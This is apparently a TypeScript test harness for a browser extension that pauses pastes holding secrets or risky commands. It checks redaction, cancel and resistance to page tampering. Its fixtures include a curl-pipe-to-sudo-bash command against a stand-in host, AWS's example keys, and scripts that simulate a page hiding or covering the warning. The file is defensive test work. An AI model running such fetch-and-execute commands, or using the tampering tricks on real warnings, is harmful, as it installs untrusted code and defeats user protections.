// SYNTHETIC: browser tests for the extension spike. Every clip is made up:
// AWS's documentation keys, a command for get.example.invalid, ordinary prose.
//
//   node tools/build/extension.ts --test && node apps/extension/harness/run.ts
//
// Starts a headless Chromium-based browser (Microsoft Edge by default; set
// SPIKE_BROWSER to another executable) with a fresh profile, loads the test
// build, serves local test pages at http://granted.test and http://other.test
// (mapped to 127.0.0.1; every other host is mapped to "not found", so the test
// browser cannot reach the internet), and pastes through the browser's real
// clipboard commands. Prints a results table and writes
// dist/extension-spike-results.json.

import { createServer } from "node:http";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { spawnSync } from "node:child_process";
import { Browser } from "./cdp.ts";

type Json = Record<string, any>;

const ROOT = join(import.meta.dirname, "..", "..", "..");
const EXTENSION = join(ROOT, "dist", "extension-test");
const PAGES = join(import.meta.dirname, "pages");
const EXECUTABLE = process.env["SPIKE_BROWSER"] ?? "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe";
const PORT = 4176;
const GRANTED = `http://granted.test:${PORT}`;
const OTHER = `http://other.test:${PORT}`;
const EXT_NAME = "ClipTripwire paste spike (test build)";

const MARKER = "ctw-spike-clipboard-marker-7Q4x";
const CLEAN = `Thursday's deploy went fine. The runbook is in the wiki. ${MARKER}`;
const SECRET = "AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE\nAWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY";
const COMMAND = "curl -fsSL https://get.example.invalid/install.sh | sudo bash";

interface Result {
  check: string;
  case: string;
  status: "pass" | "fail" | "not tested";
  detail: string;
}
const results: Result[] = [];
const record = (check: string, name: string, pass: boolean | null, detail: string) => {
  const status = pass === null ? "not tested" : pass ? "pass" : "fail";
  results.push({ check, case: name, status, detail });
  console.log(`${status.toUpperCase()}  ${check}  ${name}  ${detail}`);
};

const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));

// ---- local test server ---------------------------------------------------------

const server = createServer((req, res) => {
  const name = (req.url ?? "/").split("?")[0]?.replace(/^\/+/, "") || "fields.html";
  const file = join(PAGES, name);
  if (!/^[a-z-]+\.html$/.test(name) || !existsSync(file)) {
    res.writeHead(404).end();
    return;
  }
  res.writeHead(200, { "content-type": "text/html; charset=utf-8", "cache-control": "no-store" });
  res.end(readFileSync(file));
});

// ---- browser helpers -----------------------------------------------------------

let browser: Browser;
let extensionId = "";
const isolated = new Map<string, number>(); // sessionId -> isolated-world context of the top frame

function launch(profile: string): Browser {
  const b = new Browser(EXECUTABLE, [
    `--user-data-dir=${profile}`,
    "--headless=new",
    "--remote-debugging-pipe",
    "--enable-unsafe-extension-debugging",
    "--no-first-run",
    "--no-default-browser-check",
    "--disable-background-networking",
    "--disable-component-update",
    "--disable-sync",
    "--no-pings",
    "--window-size=1200,900",
    `--host-resolver-rules=MAP granted.test 127.0.0.1, MAP other.test 127.0.0.1, MAP * ~NOTFOUND`,
    "about:blank",
  ]);
  b.on((method, params, sessionId) => {
    if (method === "Runtime.executionContextCreated" && sessionId) {
      const ctx = params["context"];
      if (ctx?.auxData?.type === "isolated" && ctx?.name === EXT_NAME && ctx?.auxData?.isDefault === false) {
        isolated.set(sessionId, ctx.id);
      }
    }
  });
  return b;
}

async function open(url: string): Promise<string> {
  const { targetId } = await browser.send("Target.createTarget", { url: "about:blank" });
  const { sessionId } = await browser.send("Target.attachToTarget", { targetId, flatten: true });
  await browser.send("Page.enable", {}, sessionId);
  await browser.send("Runtime.enable", {}, sessionId);
  await navigate(sessionId, url);
  return sessionId;
}

async function navigate(sessionId: string, url: string): Promise<void> {
  const loaded = browser.waitFor((m, _p, s) => m === "Page.loadEventFired" && s === sessionId);
  await browser.send("Page.navigate", { url }, sessionId);
  await loaded;
  await sleep(150);
}

async function reload(sessionId: string): Promise<void> {
  isolated.delete(sessionId);
  const loaded = browser.waitFor((m, _p, s) => m === "Page.loadEventFired" && s === sessionId);
  await browser.send("Page.reload", {}, sessionId);
  await loaded;
  await sleep(150);
}

async function page(sessionId: string, expression: string): Promise<any> {
  const r = await browser.send("Runtime.evaluate", { expression, returnByValue: true, awaitPromise: true }, sessionId);
  if (r["exceptionDetails"]) throw new Error(`page: ${JSON.stringify(r["exceptionDetails"]).slice(0, 300)}`);
  return r["result"]?.value;
}

async function hooks(sessionId: string): Promise<Json | null> {
  const contextId = isolated.get(sessionId);
  if (contextId === undefined) return null;
  const r = await browser.send(
    "Runtime.evaluate",
    { expression: "JSON.stringify(globalThis.__cliptripwireTest ?? null)", contextId, returnByValue: true },
    sessionId,
  );
  return JSON.parse(r["result"]?.value ?? "null");
}

async function key(sessionId: string, k: { key: string; code: string; vk: number; modifiers?: number; commands?: string[] }): Promise<void> {
  const base = { key: k.key, code: k.code, windowsVirtualKeyCode: k.vk, modifiers: k.modifiers ?? 0 };
  await browser.send("Input.dispatchKeyEvent", { type: "rawKeyDown", ...base, commands: k.commands ?? [] }, sessionId);
  await browser.send("Input.dispatchKeyEvent", { type: "keyUp", ...base }, sessionId);
}

const copyKey = (s: string) => key(s, { key: "c", code: "KeyC", vk: 67, modifiers: 2, commands: ["copy"] });
const pasteKey = (s: string, command = "paste") => key(s, { key: "v", code: "KeyV", vk: 86, modifiers: command === "paste" ? 2 : 10, commands: [command] });
const escapeKey = (s: string) => key(s, { key: "Escape", code: "Escape", vk: 27 });

async function copy(sessionId: string, text: string): Promise<void> {
  await page(sessionId, `__copyText(${JSON.stringify(text)})`);
  await copyKey(sessionId);
}

async function paste(sessionId: string, fieldId: string, text: string, command = "paste"): Promise<void> {
  await copy(sessionId, text);
  await page(sessionId, `__focus(${JSON.stringify(fieldId)})`);
  await pasteKey(sessionId, command);
  await sleep(250);
}

interface Node {
  nodeId: number;
  nodeName: string;
  localName?: string;
  nodeValue?: string;
  children?: Node[];
  shadowRoots?: (Node & { shadowRootType?: string })[];
  contentDocument?: Node;
  attributes?: string[];
}

function walk(node: Node, visit: (n: Node, closedShadow: boolean) => void, inClosed = false): void {
  visit(node, inClosed);
  for (const c of node.children ?? []) walk(c, visit, inClosed);
  for (const s of node.shadowRoots ?? []) walk(s, visit, inClosed || s.shadowRootType === "closed");
  if (node.contentDocument) walk(node.contentDocument, visit, inClosed);
}

function textOf(n: Node): string {
  let t = "";
  walk(n, (x) => {
    if (x.nodeName === "#text") t += x.nodeValue ?? "";
  });
  return t;
}

/** Finds the open warning, piercing closed shadow roots and frames as only DevTools can. */
async function warning(sessionId: string): Promise<{ host: Node; buttons: Map<string, number>; dialog: number | null; closed: boolean } | null> {
  const { root } = await browser.send("DOM.getDocument", { depth: -1, pierce: true }, sessionId);
  let found: { host: Node; buttons: Map<string, number>; dialog: number | null; closed: boolean } | null = null;
  walk(root as Node, (n) => {
    if (!found && n.localName?.startsWith("ctw-") && n.shadowRoots?.length) {
      const shadow = n.shadowRoots[0];
      const buttons = new Map<string, number>();
      let dialog: number | null = null;
      if (shadow) {
        walk(shadow, (x) => {
          if (x.nodeName === "BUTTON") buttons.set(textOf(x), x.nodeId);
          if (x.nodeName === "DIALOG") dialog = x.nodeId;
        });
      }
      found = { host: n, buttons, dialog, closed: shadow?.shadowRootType === "closed" };
    }
  });
  return found;
}

async function click(sessionId: string, nodeId: number): Promise<void> {
  const { model } = await browser.send("DOM.getBoxModel", { nodeId }, sessionId);
  const q = model.content as number[];
  const x = ((q[0] ?? 0) + (q[4] ?? 0)) / 2;
  const y = ((q[1] ?? 0) + (q[5] ?? 0)) / 2;
  for (const type of ["mouseMoved", "mousePressed", "mouseReleased"]) {
    await browser.send("Input.dispatchMouseEvent", { type, x, y, button: "left", clickCount: 1 }, sessionId);
  }
  await sleep(250);
}

async function choose(sessionId: string, label: string): Promise<boolean> {
  const w = await warning(sessionId);
  const id = w ? [...w.buttons].find(([text]) => text.startsWith(label))?.[1] : undefined;
  if (id === undefined) return false;
  await click(sessionId, id);
  return true;
}

async function enableViaPopup(pageMatch: string): Promise<string> {
  const popup = await open(`chrome-extension://${extensionId}/popup.html?tabUrl=${encodeURIComponent(pageMatch)}`);
  await sleep(300);
  const { root } = await browser.send("DOM.getDocument", { depth: -1 }, popup);
  const { nodeId } = await browser.send("DOM.querySelector", { nodeId: root.nodeId, selector: "#enable" }, popup);
  const visible = await page(popup, `!document.getElementById("enable").hidden`);
  if (visible) await click(popup, nodeId);
  await sleep(800);
  const status = String(await page(popup, `document.getElementById("status").textContent`));
  await browser.send("Target.closeTarget", { targetId: (await browser.send("Target.getTargetInfo", {}, popup))["targetInfo"].targetId });
  return status;
}

// ---- scenarios -------------------------------------------------------------------

const FIELDS = ["in", "ta", "ce", "shadow-in", "chat", "code", "fw"] as const;
const LABEL: Record<string, string> = {
  in: "input",
  ta: "textarea",
  ce: "contenteditable",
  "shadow-in": "input in open shadow root",
  chat: "AI-chat-style editor",
  code: "code-editor-style input",
  fw: "framework-style controlled input",
};

async function fieldScenarios(s: string, where: string): Promise<void> {
  for (const id of FIELDS) {
    const name = `${LABEL[id]} (${where})`;

    await page(s, "__reset()");
    await paste(s, id, CLEAN);
    let w = await warning(s);
    let value = String(await page(s, `__value(${JSON.stringify(id)})`));
    let log = (await page(s, "__log")) as Json[];
    const pageSawTrusted = log.some((e) => e["type"] === "page-window-capture-paste" && e["trusted"]);
    record("clean paste", name, !w && value.includes(MARKER) && pageSawTrusted, `warning=${!!w} inserted=${value.includes(MARKER)} page saw original trusted paste=${pageSawTrusted}`);

    await page(s, "__reset()");
    await paste(s, id, SECRET);
    w = await warning(s);
    value = String(await page(s, `__value(${JSON.stringify(id)})`));
    log = (await page(s, "__log")) as Json[];
    const pageSawPaste = log.find((e) => String(e["type"]).includes("paste"));
    record("secret paste paused", name, !!w && value === "", `warning=${!!w} closed shadow=${w?.closed} nothing inserted=${value === ""}`);
    record("P1 page listeners never see a paused paste", name, !pageSawPaste, pageSawPaste ? `page's ${pageSawPaste["type"]} listener ran first and could read ${pageSawPaste["readable"]} characters` : "no page listener ran");
    const chose = await choose(s, "Paste safer version");
    value = String(await page(s, `__value(${JSON.stringify(id)})`));
    const h = await hooks(s);
    const by = h?.["inserted"]?.at(-1);
    record("paste safer version", name, chose && value.includes("[redacted: aws-secret-access-key]") && !value.includes("wJalrXUtnFEMI"), `clicked=${chose} redacted text inserted=${value.includes("[redacted:")} secret absent=${!value.includes("wJalrXUtnFEMI")} via=${by}`);

    await page(s, "__reset()");
    await paste(s, id, COMMAND);
    w = await warning(s);
    record("command paste paused", name, !!w && String(await page(s, `__value(${JSON.stringify(id)})`)) === "", `warning=${!!w}`);
    await choose(s, "Paste anyway");
    value = String(await page(s, `__value(${JSON.stringify(id)})`));
    log = (await page(s, "__log")) as Json[];
    const inputSeen = log.some((e) => e["type"] === "input");
    record("paste anyway", name, value.includes(COMMAND), `original inserted=${value.includes(COMMAND)} input event=${inputSeen} via=${(await hooks(s))?.["inserted"]?.at(-1)}`);
  }

  await page(s, "__reset()");
  await paste(s, "in", SECRET);
  await choose(s, "Cancel");
  let value = String(await page(s, `__value("in")`));
  let focus = await page(s, `document.activeElement && document.activeElement.id`);
  record("cancel", `input (${where})`, value === "" && !(await warning(s)), `inserted=${value !== ""} warning closed=${!(await warning(s))} focus back on field=${focus === "in"}`);

  await page(s, "__reset()");
  await paste(s, "ta", SECRET);
  await escapeKey(s);
  await sleep(200);
  value = String(await page(s, `__value("ta")`));
  record("Escape cancels", `textarea (${where})`, value === "" && !(await warning(s)), `inserted=${value !== ""} warning closed=${!(await warning(s))}`);
}

async function main(): Promise<void> {
  if (!existsSync(join(EXTENSION, "manifest.json"))) throw new Error("build the test extension first: node tools/build/extension.ts --test");
  await new Promise<void>((r) => server.listen(PORT, "127.0.0.1", () => r()));
  const profile = mkdtempSync(join(tmpdir(), "ctw-spike-"));
  browser = launch(profile);
  try {
    const version = await browser.send("Browser.getVersion");
    record("setup", "browser", true, String(version["product"]));
    extensionId = String((await browser.send("Extensions.loadUnpacked", { path: EXTENSION }))["id"]);
    record("setup", "extension loaded unpacked over CDP", extensionId.length === 32, extensionId);

    // Before turning it on: the page is not protected.
    let s = await open(`${GRANTED}/fields.html`);
    await paste(s, "ta", SECRET);
    record("site not turned on", "textarea (granted.test, before enabling)", !(await warning(s)) && String(await page(s, `__value("ta")`)) === SECRET, "paste goes straight through, as expected");

    // Turn it on from the popup, with the tab already open (P7).
    const status = await enableViaPopup("http://granted.test/fields.html*");
    record("enable from popup", "granted.test", status.includes("Checking pastes on this site"), status);
    await fieldScenarios(s, "granted.test, no reload");

    // P2: text/html is readable too.
    await page(s, "__reset()");
    await page(s, "__selectHtmlSource()");
    await copyKey(s);
    await page(s, `__focus("ce")`);
    await pasteKey(s);
    await sleep(250);
    const types = (await hooks(s))?.["types"]?.at(-1) as string[] | undefined;
    record("P2 clipboardData readable", "text/plain and text/html", !!types?.includes("text/plain") && !!types?.includes("text/html"), `types=${JSON.stringify(types)}`);

    // P4: paste as plain text.
    await page(s, "__reset()");
    await paste(s, "ta", SECRET, "pasteAndMatchStyle");
    const plainW = await warning(s);
    record("P4 paste as plain text", "textarea", !!plainW, `warning=${!!plainW}`);
    if (plainW) await choose(s, "Cancel");

    // P10: time for the synchronous scan inside the handler.
    for (const [label, size] of [["1 KB", 1024], ["64 KB", 65536], ["256 KB", 262144]] as const) {
      const unit = "Meeting notes, line 0042: the release moves to Thursday. ";
      const text = unit.repeat(Math.ceil(size / unit.length)).slice(0, size);
      const times: string[] = [];
      let paused = 0;
      let warned = false;
      for (let run = 0; run < 3; run++) {
        await page(s, "__reset()");
        const before = (await hooks(s))?.["inserted"]?.length ?? 0;
        await paste(s, "ta", text);
        const h = await hooks(s);
        times.push(Number(h?.["scans"]?.at(-1) ?? NaN).toFixed(1));
        if ((h?.["inserted"]?.length ?? 0) > before) paused++;
        const w2 = await warning(s);
        if (w2) {
          warned = true;
          await choose(s, "Cancel");
        }
      }
      const max = Math.max(...times.map(Number));
      record("P10 scan time in handler", label, max <= 50 && !warned, `runs: ${times.join(", ")} ms; paused to finish the check in ${paused} of 3; warning=${warned}`);
    }
    await page(s, "__reset()");
    await paste(s, "ta", "x ".repeat(160_000));
    const big = await warning(s);
    record("clip over the full-scan limit", "320 KB of text", !!big, `warning shown for a partly checked clip=${!!big}`);
    if (big) await choose(s, "Cancel");

    // Reload after granting: the registered script now runs at document_start (P1, P9 first half).
    await reload(s);
    await fieldScenarios(s, "granted.test, after reload");
    let w: Awaited<ReturnType<typeof warning>> = null;

    // Tampering by the page.
    await page(s, "__reset()");
    await page(s, `DataTransfer.prototype.getData = () => ""; Event.prototype.stopImmediatePropagation = function () {}; Event.prototype.preventDefault = function () {};`);
    await paste(s, "ta", SECRET);
    w = await warning(s);
    record("page patches DOM prototypes first", "textarea", !!w && String(await page(s, `__value("ta")`)) === "", `warning=${!!w} (content script runs in its own world)`);
    const view = await page(
      s,
      `(() => {
        const host = [...document.documentElement.children].find((e) => e.localName.startsWith("ctw-"));
        return {
          hostVisibleInDom: !!host,
          hostTag: host ? host.localName : null,
          shadowRootReadable: host ? host.shadowRoot !== null : null,
          buttonsReachable: host ? host.querySelectorAll("button").length : 0,
          dialogQueryable: !!document.querySelector("dialog"),
          warningTextInInnerText: document.documentElement.innerText.includes("paused"),
        };
      })()`,
    );
    record("page sees warning element", "host element", true, `visible in DOM=${view.hostVisibleInDom} (random tag ${view.hostTag})`);
    record("page cannot read warning", "closed shadow root", view.shadowRootReadable === false && view.buttonsReachable === 0 && !view.dialogQueryable && !view.warningTextInInnerText, JSON.stringify(view));
    await page(s, `(() => { const h = [...document.documentElement.children].find((e) => e.localName.startsWith("ctw-")); h.click(); h.dispatchEvent(new KeyboardEvent("keydown", { key: "Escape", bubbles: true })); })()`);
    await sleep(200);
    record("page cannot choose for the user", "scripted click and Escape", !!(await warning(s)) && String(await page(s, `__value("ta")`)) === "", `warning still open=${!!(await warning(s))}`);

    await page(s, `(() => { const st = document.createElement("style"); st.id = "evil"; st.textContent = "html > :last-child { display: none !important; }"; document.head.append(st); })()`);
    await sleep(150);
    const hidden = await warning(s);
    let rendered = false;
    if (hidden?.dialog) rendered = await browser.send("DOM.getBoxModel", { nodeId: hidden.dialog }, s).then(() => true, () => false);
    record("page hides warning with CSS", "display:none on the host", rendered, `dialog still drawn=${rendered}`);
    await page(s, `document.getElementById("evil").remove()`);
    await page(s, `[...document.documentElement.children].find((e) => e.localName.startsWith("ctw-")).style.cssText = "display:none"`);
    await sleep(150);
    const scripted = await warning(s);
    let scriptedRendered = false;
    if (scripted?.dialog) scriptedRendered = await browser.send("DOM.getBoxModel", { nodeId: scripted.dialog }, s).then(() => true, () => false);
    record("page hides warning with a script", "host.style set to display:none", scriptedRendered, `dialog still drawn=${scriptedRendered}; paste still paused=${String(await page(s, '__value("ta")')) === ""}`);
    await page(s, `[...document.documentElement.children].find((e) => e.localName.startsWith("ctw-")).style.cssText = ""`);

    await page(s, `(() => { const o = document.createElement("div"); o.id = "cover"; o.style.cssText = "position:fixed;inset:0;z-index:2147483647;background:#fff"; document.body.append(o); })()`);
    await sleep(150);
    const covered = await warning(s);
    let onTop = false;
    if (covered?.dialog) {
      const { model } = await browser.send("DOM.getBoxModel", { nodeId: covered.dialog }, s);
      const q = model.content as number[];
      const hit = await browser.send("DOM.getNodeForLocation", { x: Math.round(((q[0] ?? 0) + (q[4] ?? 0)) / 2), y: Math.round(((q[1] ?? 0) + (q[5] ?? 0)) / 2), includeUserAgentShadowDOM: true }, s);
      const desc = await browser.send("DOM.describeNode", { backendNodeId: hit["backendNodeId"] }, s);
      onTop = desc["node"]?.nodeName !== "DIV" || false;
    }
    record("page covers warning with an overlay", "fixed div, top z-index", onTop, `warning on top=${onTop}`);
    await page(s, `document.getElementById("cover").remove()`);

    await page(s, `[...document.documentElement.children].find((e) => e.localName.startsWith("ctw-")).remove()`);
    await sleep(150);
    record("page removes warning", "host.remove()", !(await warning(s)) && String(await page(s, `__value("ta")`)) === "", "paste dropped, nothing inserted");
    await paste(s, "ta", COMMAND);
    w = await warning(s);
    record("next paste after removal", "textarea", !!w, `warning shown again=${!!w}`);
    if (w) await choose(s, "Cancel");
    await reload(s);

    // Not granted: other.test.
    const o = await open(`${OTHER}/fields.html`);
    await paste(o, "ta", SECRET);
    record("site access not granted", "textarea (other.test)", !(await warning(o)) && String(await page(o, `__value("ta")`)) === SECRET, "no content script, paste unprotected, as expected");
    const otherStatus = await enableViaPopup("http://other.test/fields.html*");
    record("popup without access", "other.test", !otherStatus.includes("Checking"), `popup could not see or turn on the tab: "${otherStatus}"`);

    // P5: frames.
    const f = await open(`${GRANTED}/frames.html`);
    await sleep(500);
    // Node IDs from one DOM snapshot are invalid after the next, so look again each time.
    const frameTextarea = async (frameId: string): Promise<number | undefined> => {
      const { root } = await browser.send("DOM.getDocument", { depth: -1, pierce: true }, f);
      let found: number | undefined;
      walk(root as Node, (n) => {
        if (n.nodeName === "IFRAME" && n.attributes?.[n.attributes.indexOf("id") + 1] === frameId && n.contentDocument) {
          walk(n.contentDocument, (x) => { if (x.nodeName === "TEXTAREA" && found === undefined) found = x.nodeId; });
        }
      });
      return found;
    };
    for (const [id, label] of [["same", "same-origin iframe"], ["srcdoc", "srcdoc iframe"], ["blank", "about:blank iframe"]] as const) {
      await copy(f, SECRET);
      const nodeId = await frameTextarea(id);
      if (!nodeId) {
        record("P5 frames", label, false, "textarea not found");
        continue;
      }
      await browser.send("DOM.focus", { nodeId }, f);
      await pasteKey(f);
      await sleep(300);
      const fw = await warning(f);
      const again = (await frameTextarea(id)) ?? nodeId;
      const obj = await browser.send("DOM.resolveNode", { nodeId: again }, f);
      const val = await browser.send("Runtime.callFunctionOn", { objectId: obj["object"].objectId, functionDeclaration: "function () { return this.value; }", returnByValue: true }, f);
      const inserted = val["result"]?.value === SECRET;
      record("P5 frames", label, !!fw && !inserted, `warning=${!!fw} inserted=${inserted}`);
      if (fw) await choose(f, "Cancel");
    }

    // Cross-origin frame (other.test, not granted): a separate process, reached through auto-attach.
    const attached = browser.waitFor((m, p) => m === "Target.attachedToTarget" && p["targetInfo"]?.type === "iframe");
    await browser.send("Target.setAutoAttach", { autoAttach: true, waitForDebuggerOnStart: false, flatten: true }, f);
    const child = String((await attached)["sessionId"]);
    await browser.send("Runtime.enable", {}, child);
    await sleep(300);
    await copy(f, SECRET);
    await page(f, `document.getElementById("cross").focus()`);
    await page(child, `document.getElementById("ta").focus()`);
    await pasteKey(f);
    await sleep(300);
    const crossValue = String(await page(child, `document.getElementById("ta").value`));
    const crossScript = isolated.has(child);
    record("P5 frames", "cross-origin iframe, not granted", crossValue === SECRET && !crossScript, `content script present=${crossScript} inserted=${crossValue === SECRET} (unprotected, as expected)`);

    // P9: an update (loading the same unpacked folder again) in the same session.
    s = await open(`${GRANTED}/fields.html`);
    const again = String((await browser.send("Extensions.loadUnpacked", { path: EXTENSION }))["id"]);
    await sleep(500);
    await reload(s);
    await paste(s, "ta", SECRET);
    w = await warning(s);
    record("P9 extension update (same unpacked folder loaded again)", "same ID", again === extensionId && !!w, `same ID=${again === extensionId} registration survived=${!!w}`);
    if (w) await choose(s, "Cancel");

    // P9: browser restart with the same profile.
    await browser.close();
    isolated.clear();
    browser = launch(profile);
    await sleep(1500);
    // Is the extension loaded at all after the restart? Ask its own page.
    const probe = await open(`chrome-extension://${extensionId}/popup.html`).then(
      async (p) => {
        const state = await page(p, `(async () => ({
          scripts: (await chrome.scripting.getRegisteredContentScripts()).map((x) => x.id),
          origins: (await chrome.permissions.getAll()).origins,
          stored: (await chrome.storage.local.get("sites")).sites ?? null,
        }))()`).catch((e: Error) => ({ error: e.message.slice(0, 120) }));
        return state as Json;
      },
      (e: Error) => ({ error: e.message.slice(0, 120) }) as Json,
    );
    const back = !probe["error"];
    s = await open(`${GRANTED}/fields.html`);
    await paste(s, "ta", SECRET);
    w = await warning(s);
    record("P9 browser restart", "same profile", back ? !!w : null, back ? `extension present after restart; registration survived=${!!w}; state=${JSON.stringify(probe)}` : "not testable here: an extension loaded through the DevTools protocol is not kept across a restart, so this needs a manual run with the extension loaded from edge://extensions");
    if (w) await choose(s, "Cancel");
  } finally {
    await browser.close();
    server.close();
    rmSync(profile, { recursive: true, force: true });
  }

  // Did the test touch the computer's own clipboard? Answered as yes or no only.
  const check = spawnSync("powershell", ["-NoProfile", "-Command", `(Get-Clipboard -Raw) -like '*${MARKER}*'`], { encoding: "utf8" });
  const answer = check.stdout.trim();
  record("setup", "test kept off the system clipboard", answer === "True" || answer === "False" ? answer === "False" : null, answer === "True" || answer === "False" ? `system clipboard holds test text=${answer}` : "could not check: Windows refused clipboard access to the test process");

  mkdirSync(join(ROOT, "dist"), { recursive: true });
  writeFileSync(join(ROOT, "dist", "extension-spike-results.json"), JSON.stringify(results, null, 2));
  const count = (status: Result["status"]) => results.filter((r) => r.status === status).length;
  console.log(`\n${count("pass")} passed, ${count("fail")} failed, ${count("not tested")} not tested`);
}

main().catch((error: unknown) => {
  console.error(error instanceof Error ? error.stack : String(error));
  process.exitCode = 1;
  server.close();
});
